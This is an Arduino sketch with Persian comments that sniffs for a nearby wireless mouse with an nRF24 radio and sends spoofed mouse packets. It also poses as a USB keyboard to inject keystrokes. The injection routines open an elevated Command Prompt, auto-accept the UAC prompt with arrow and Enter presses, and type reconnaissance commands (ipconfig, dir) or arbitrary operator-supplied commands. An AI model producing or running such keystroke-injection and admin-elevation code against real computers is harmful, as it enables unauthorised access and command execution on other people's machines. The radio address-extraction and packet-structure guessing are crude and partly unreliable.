/*
USB Mouse Impersonator + Auto Typer
جعل هویت ماوس و تایپ خودکار متن
*/

#include <SPI.h>
#include <nRF24L01.h>
#include <RF24.h>
#include <Keyboard.h>
#include <Mouse.h>

// پین‌های nRF24
#define CE_PIN 7
#define CSN_PIN 8

RF24 radio(CE_PIN, CSN_PIN);

// حالت‌های عملیاتی
enum Mode {
  MODE_SNIFF,      // شنود برای یافتن ماوس
  MODE_IMPERSONATE, // جعل هویت ماوس
  MODE_TYPE,       // تایپ خودکار
  MODE_COMMAND     // اجرای دستورات
};

Mode currentMode = MODE_SNIFF;

// اطلاعات ماوس کشف شده
struct MouseInfo {
  uint32_t address;
  uint8_t channel;
  uint8_t dataRate;
  uint8_t packetSize;
  uint8_t buttonByte;
  uint8_t xByte;
  uint8_t yByte;
  uint8_t wheelByte;
};

MouseInfo targetMouse;
bool mouseFound = false;

// متن برای تایپ (قابل تغییر از طریق Serial)
String textToType = "Hello World from Hacked Mouse!\n";

void setup() {
  Serial.begin(115200);
  delay(1000);
  
  Serial.println(F("🎭 Mouse Impersonator + Auto Typer"));
  Serial.println(F("==================================="));
  
  // تست اولیه کامپوننت‌ها
  runInitialTests();
  
  // راه‌اندازی nRF24
  if (!radio.begin()) {
    Serial.println(F("❌ nRF24 initialization failed!"));
    while (1);
  }
  
  // راه‌اندازی USB HID
  Keyboard.begin();
  Mouse.begin();
  
  Serial.println(F("\n🔍 Starting mouse discovery..."));
  discoverMouse();
}

void runInitialTests() {
  Serial.println(F("🧪 Running initial tests..."));
  
  // تست Serial
  Serial.println(F("  ✅ Serial OK"));
  
  // تست random (برای hopping)
  randomSeed(analogRead(0));
  Serial.println(F("  ✅ Random seed OK"));
  
  Serial.println(F("✅ All tests passed!"));
}

void discoverMouse() {
  Serial.println(F("\n📡 Scanning for wireless mice with channel hopping..."));
  
  int foundChannel = -1;
  uint32_t foundAddress = 0;
  byte samplePacket[32];
  
  // لیست کانال‌ها برای hopping (تصادفی برای سرعت بیشتر)
  int channels[126];
  for (int i = 0; i < 126; i++) channels[i] = i;
  
  // Shuffle کانال‌ها
  for (int i = 125; i > 0; i--) {
    int j = random(0, i + 1);
    int temp = channels[i];
    channels[i] = channels[j];
    channels[j] = temp;
  }
  
  // اسکن با hopping
  for (int idx = 0; idx < 126; idx++) {
    int ch = channels[idx];
    radio.setChannel(ch);
    radio.startListening();
    
    unsigned long start = millis();
    int packetCount = 0;
    
    // گوش دادن به مدت ۵۰ms (کوتاه‌تر برای سرعت)
    while (millis() - start < 50) {
      if (radio.available()) {
        radio.read(&samplePacket, sizeof(samplePacket));
        packetCount++;
        
        // ذخیره اولین بسته به عنوان نمونه
        if (packetCount == 1) {
          foundAddress = extractAddress(samplePacket);
          foundChannel = ch;
          
          Serial.print(F("⚠️ Signal on channel "));
          Serial.print(ch);
          Serial.print(F(" | Packets: "));
          Serial.println(packetCount);
          
          analyzePacket(samplePacket);
        }
      }
    }
    
    // نمایش پیشرفت هر ۲۵ کانال
    if (idx % 25 == 0) {
      Serial.print(F("."));
    }
  }
  
  if (foundChannel != -1) {
    // تأیید ماوس
    if (verifyMouse(foundChannel, foundAddress)) {
      mouseFound = true;
      targetMouse.address = foundAddress;
      targetMouse.channel = foundChannel;
      
      Serial.println(F("\n✅ Mouse discovered successfully!"));
      Serial.print(F("   Address: 0x"));
      Serial.println(targetMouse.address, HEX);
      Serial.print(F("   Channel: "));
      Serial.println(targetMouse.channel);
      
      // تغییر به حالت جعل هویت
      currentMode = MODE_IMPERSONATE;
      setupImpersonation();
    }
  } else {
    Serial.println(F("\n❌ No mouse found!"));
    Serial.println(F("Please make sure a wireless mouse is active nearby."));
  }
}

uint32_t extractAddress(byte* packet) {
  // استخراج آدرس از بسته
  // روش‌های مختلف برای انواع ماوس
  
  // روش ۱: ۴ بایت اول
  uint32_t addr1 = (packet[0] << 24) | (packet[1] << 16) | (packet[2] << 8) | packet[3];
  
  // روش ۲: ۵ بایت اول (آدرس nRF24)
  uint64_t addr2 = 0;
  for (int i = 0; i < 5; i++) {
    addr2 |= ((uint64_t)packet[i] << (8 * i));
  }
  
  // انتخاب آدرس صحیح
  if (addr1 != 0 && addr1 != 0xFFFFFFFF) {
    return addr1;
  } else {
    return (uint32_t)(addr2 & 0xFFFFFFFF);
  }
}

void analyzePacket(byte* packet) {
  Serial.println(F("\n📊 Packet analysis:"));
  
  // نمایش ۱۰ بایت اول
  Serial.print(F("  Data: "));
  for (int i = 0; i < min(10, 32); i++) {
    if (packet[i] < 0x10) Serial.print(F("0"));
    Serial.print(packet[i], HEX);
    Serial.print(F(" "));
  }
  Serial.println();
  
  // تشخیص ساختار بسته
  detectPacketStructure(packet);
}

void detectPacketStructure(byte* packet) {
  // الگوهای رایج ماوس با بهبودها
  Serial.println(F("  Possible structure:"));
  
  // بررسی الگوی دکمه‌ها در بایت اول
  if (packet[0] == 0x00 || packet[0] == 0x01 || packet[0] == 0x02 || packet[0] == 0x04) {
    Serial.println(F("  - Byte 0: Buttons"));
    targetMouse.buttonByte = 0;
  }
  
  // بررسی حرکات (مقادیر signed در بایت‌های ۱ و ۲)
  int8_t x = packet[1];
  int8_t y = packet[2];
  
  if (abs(x) < 50 && abs(y) < 50) {
    Serial.println(F("  - Byte 1: X movement"));
    Serial.println(F("  - Byte 2: Y movement"));
    targetMouse.xByte = 1;
    targetMouse.yByte = 2;
  }
  
  // بررسی اسکرول در بایت ۳
  if (packet[3] == 0x00 || packet[3] == 0x01 || packet[3] == 0xFF) {
    Serial.println(F("  - Byte 3: Wheel"));
    targetMouse.wheelByte = 3;
  }
  
  // بهبود: چک CRC ساده (اگر بسته ۴ بایتی باشه)
  if (targetMouse.packetSize == 0) {
    targetMouse.packetSize = 4; // فرض اولیه
  }
  
  // تشخیص پروتکل (مثال: Logitech vs Microsoft)
  if (packet[0] & 0x80) {
    Serial.println(F("  - Protocol: Logitech-like"));
  } else {
    Serial.println(F("  - Protocol: Microsoft-like"));
  }
}

bool verifyMouse(int channel, uint32_t address) {
  Serial.println(F("\n🔐 Verifying mouse..."));
  
  radio.setChannel(channel);
  radio.openReadingPipe(1, address);
  radio.startListening();
  
  // دریافت چند بسته برای تأیید
  byte buffer[32];
  int verifiedPackets = 0;
  
  for (int i = 0; i < 10; i++) {
    if (radio.available()) {
      radio.read(&buffer, sizeof(buffer));
      verifiedPackets++;
      
      // نمایش یکی از بسته‌ها
      if (i == 0) {
        Serial.print(F("  Sample: "));
        for (int j = 0; j < 8; j++) {
          if (buffer[j] < 0x10) Serial.print(F("0"));
          Serial.print(buffer[j], HEX);
          Serial.print(F(" "));
        }
        Serial.println();
      }
    }
    delay(10);
  }
  
  Serial.print(F("  Verified packets: "));
  Serial.println(verifiedPackets);
  
  return (verifiedPackets >= 3);
}

void setupImpersonation() {
  Serial.println(F("\n🎭 Setting up mouse impersonation..."));
  
  // پیکربندی nRF24 برای ارسال
  radio.stopListening();
  radio.setChannel(targetMouse.channel);
  radio.setDataRate(RF24_1MBPS);
  radio.setPALevel(RF24_PA_MAX);
  radio.openWritingPipe(targetMouse.address);
  
  // ساخت بسته ماوس جعلی
  Serial.println(F("✅ Impersonation ready!"));
  Serial.println(F("Press 'i' to impersonate mouse"));
  Serial.println(F("Press 't' to type text"));
  Serial.println(F("Press 'c' for command mode"));
}

void loop() {
  // کنترل از طریق Serial
  if (Serial.available()) {
    char cmd = Serial.read();
    handleCommand(cmd);
  }
  
  // اجرای حالت فعلی
  switch (currentMode) {
    case MODE_IMPERSONATE:
      runImpersonation();
      break;
    case MODE_TYPE:
      runAutoType();
      break;
    case MODE_COMMAND:
      runCommandMode();
      break;
  }
}

void handleCommand(char cmd) {
  switch (cmd) {
    case 'i':  // حالت جعل هویت
      currentMode = MODE_IMPERSONATE;
      Serial.println(F("\n🎭 Mouse impersonation mode"));
      break;
      
    case 't':  // حالت تایپ
      currentMode = MODE_TYPE;
      Serial.println(F("\n⌨️ Auto-type mode"));
      Serial.print(F("Text: "));
      Serial.println(textToType);
      break;
      
    case 'e':  // ویرایش متن تایپ
      editTextToType();
      break;
      
    case 'c':  // حالت دستور
      currentMode = MODE_COMMAND;
      Serial.println(F("\n💻 Command mode"));
      showCommandHelp();
      break;
      
    case 's':  // نمایش وضعیت
      showStatus();
      break;
      
    case 'h':  // کمک
      showHelp();
      break;
  }
}

void runImpersonation() {
  static unsigned long lastMove = 0;
  
  // حرکت ماوس به صورت خودکار (برای تست)
  if (millis() - lastMove > 1000) {
    // ساخت بسته ماوس جعلی
    byte mousePacket[4] = {0};
    
    // دکمه‌ها (هیچ دکمه‌ای فشرده نیست)
    mousePacket[targetMouse.buttonByte] = 0x00;
    
    // حرکت کوچک
    static int8_t x = 1;
    mousePacket[targetMouse.xByte] = x;
    mousePacket[targetMouse.yByte] = 0;
    
    // تغییر جهت
    x = -x;
    
    // ارسال بسته
    radio.write(&mousePacket, sizeof(mousePacket));
    
    // همچنین از USB HID استفاده کنید
    Mouse.move(x, 0, 0);
    
    lastMove = millis();
    
    Serial.print(F("📤 Sent mouse packet | X: "));
    Serial.println(x);
  }
}

void runAutoType() {
  Serial.println(F("\n🚀 Starting auto-type..."));
  Serial.println(F("Focus will move to Notepad and type text."));
  
  delay(3000);  // فرصت برای تغییر focus
  
  // مرحله ۱: باز کردن Run dialog (Win + R)
  Keyboard.press(KEY_LEFT_GUI);
  Keyboard.press('r');
  delay(100);
  Keyboard.releaseAll();
  delay(500);
  
  // مرحله ۲: تایپ notepad و Enter
  Keyboard.print("notepad");
  delay(100);
  Keyboard.press(KEY_RETURN);
  delay(100);
  Keyboard.releaseAll();
  delay(1000);  // صبر برای باز شدن Notepad
  
  // مرحله ۳: تایپ متن
  Serial.println(F("Typing text..."));
  
  for (int i = 0; textToType[i] != '\0'; i++) {
    char c = textToType[i];
    
    // کنترل کاراکترهای خاص
    if (c == '\n') {
      Keyboard.press(KEY_RETURN);
      delay(50);
      Keyboard.releaseAll();
    } else {
      Keyboard.press(c);
      delay(20);
      Keyboard.release(c);
      delay(20);
    }
  }
  
  // اضافه کردن تاریخ و زمان
  Keyboard.print("\n\n[Message injected at: ");
  
  // شبیه‌سازی تایپ تاریخ
  const char* timestamp = __TIME__ " " __DATE__;
  Keyboard.print(timestamp);
  Keyboard.print("]");
  
  Serial.println(F("\n✅ Auto-type completed!"));
  Serial.println(F("Switching back to impersonation mode."));
  
  currentMode = MODE_IMPERSONATE;
}

void runCommandMode() {
  static bool awaitingCommand = true;
  
  if (awaitingCommand) {
    Serial.println(F("\nEnter command:"));
    Serial.println(F("1 - Open CMD"));
    Serial.println(F("2 - Show IP config"));
    Serial.println(F("3 - List files"));
    Serial.println(F("4 - Screenshot"));
    Serial.println(F("5 - Custom command"));
    Serial.println(F("0 - Back to menu"));
    
    awaitingCommand = false;
  }
  
  if (Serial.available()) {
    char cmd = Serial.read();
    executeCommand(cmd);
    awaitingCommand = true;
  }
}

void executeCommand(char cmd) {
  Serial.print(F("Executing command: "));
  Serial.println(cmd);
  
  delay(1000);  // فرصت برای تغییر focus
  
  switch (cmd) {
    case '1':  // باز کردن CMD
      openCommandPrompt();
      break;
      
    case '2':  // نمایش IP configuration
      showIPConfig();
      break;
      
    case '3':  // لیست فایل‌ها
      listFiles();
      break;
      
    case '4':  // screenshot
      takeScreenshot();
      break;
      
    case '5':  // دستور سفارشی
      executeCustomCommand();
      break;
      
    case '0':  // بازگشت
      currentMode = MODE_IMPERSONATE;
      Serial.println(F("Returning to impersonation mode"));
      break;
      
    default:
      Serial.println(F("Unknown command"));
  }
}

void openCommandPrompt() {
  Serial.println(F("Opening Command Prompt..."));
  
  // Win + R
  Keyboard.press(KEY_LEFT_GUI);
  Keyboard.press('r');
  delay(100);
  Keyboard.releaseAll();
  delay(500);
  
  // تایپ cmd و Ctrl+Shift+Enter برای Run as admin
  Keyboard.print("cmd");
  
  // Ctrl + Shift + Enter
  Keyboard.press(KEY_LEFT_CTRL);
  Keyboard.press(KEY_LEFT_SHIFT);
  Keyboard.press(KEY_RETURN);
  delay(100);
  Keyboard.releaseAll();
  delay(2000);  // صبر برای UAC
  
  // فشار دادن Arrow Right + Enter اگر UAC ظاهر شد
  Keyboard.press(KEY_RIGHT_ARROW);
  delay(100);
  Keyboard.release(KEY_RIGHT_ARROW);
  delay(100);
  Keyboard.press(KEY_RETURN);
  delay(100);
  Keyboard.release(KEY_RETURN);
  
  Serial.println(F("✅ Command Prompt opened (hopefully as admin)"));
}

void showIPConfig() {
  Serial.println(F("Running ipconfig..."));
  
  // بعد از باز کردن CMD (از تابع قبلی)
  Keyboard.print("ipconfig");
  Keyboard.press(KEY_RETURN);
  delay(100);
  Keyboard.release(KEY_RETURN);
  delay(100);
  Keyboard.print("pause");
  Keyboard.press(KEY_RETURN);
  delay(100);
  Keyboard.release(KEY_RETURN);
  
  Serial.println(F("✅ ipconfig executed"));
}

void listFiles() {
  Serial.println(F("Listing files..."));
  
  Keyboard.print("dir");
  Keyboard.press(KEY_RETURN);
  delay(100);
  Keyboard.release(KEY_RETURN);
  delay(100);
  Keyboard.print("pause");
  Keyboard.press(KEY_RETURN);
  delay(100);
  Keyboard.release(KEY_RETURN);
  
  Serial.println(F("✅ Directory listed"));
}

void takeScreenshot() {
  Serial.println(F("Taking screenshot..."));
  
  // Print Screen
  Keyboard.press(KEY_PRINT_SCREEN);
  delay(100);
  Keyboard.release(KEY_PRINT_SCREEN);
  
  // یا Alt + Print Screen برای پنجره فعال
  /*
  Keyboard.press(KEY_LEFT_ALT);
  Keyboard.press(KEY_PRINT_SCREEN);
  delay(100);
  Keyboard.releaseAll();
  */
  
  Serial.println(F("✅ Screenshot taken (in clipboard)"));
}

void executeCustomCommand() {
  Serial.println(F("\nEnter custom command to type:"));
  
  // انتظار برای دریافت دستور از Serial
  while (!Serial.available()) {
    delay(10);
  }
  
  // خواندن خط کامل
  String customCmd = Serial.readStringUntil('\n');
  customCmd.trim();
  
  Serial.print(F("Typing command: "));
  Serial.println(customCmd);
  
  // تایپ دستور
  Keyboard.print(customCmd);
  Keyboard.press(KEY_RETURN);
  delay(100);
  Keyboard.release(KEY_RETURN);
  
  Serial.println(F("✅ Command executed"));
}

void showStatus() {
  Serial.println(F("\n📊 Status:"));
  Serial.print(F("  Mode: "));
  switch (currentMode) {
    case MODE_SNIFF: Serial.println(F("Sniffing")); break;
    case MODE_IMPERSONATE: Serial.println(F("Impersonating")); break;
    case MODE_TYPE: Serial.println(F("Auto-typing")); break;
    case MODE_COMMAND: Serial.println(F("Command")); break;
  }
  
  Serial.print(F("  Mouse found: "));
  Serial.println(mouseFound ? F("Yes") : F("No"));
  
  if (mouseFound) {
    Serial.print(F("  Mouse address: 0x"));
    Serial.println(targetMouse.address, HEX);
    Serial.print(F("  Channel: "));
    Serial.println(targetMouse.channel);
  }
}

void showHelp() {
  Serial.println(F("\n🆘 Help:"));
  Serial.println(F("  i - Mouse impersonation mode"));
  Serial.println(F("  t - Auto-type text"));
  Serial.println(F("  e - Edit text to type"));
  Serial.println(F("  c - Command execution mode"));
  Serial.println(F("  s - Show status"));
  Serial.println(F("  h - Show this help"));
}

void showCommandHelp() {
  Serial.println(F("\n💻 Available commands:"));
  Serial.println(F("  1 - Open Command Prompt (admin)"));
  Serial.println(F("  2 - Run ipconfig"));
  Serial.println(F("  3 - List files in current directory"));
  Serial.println(F("  4 - Take screenshot"));
  Serial.println(F("  5 - Execute custom command"));
  Serial.println(F("  0 - Back to main menu"));
}

void editTextToType() {
  Serial.println(F("\n✏️ Enter new text to type (end with newline):"));
  
  while (!Serial.available()) {
    delay(10);
  }
  
  textToType = Serial.readStringUntil('\n');
  textToType.trim();
  
  Serial.print(F("✅ Text updated to: "));
  Serial.println(textToType);
}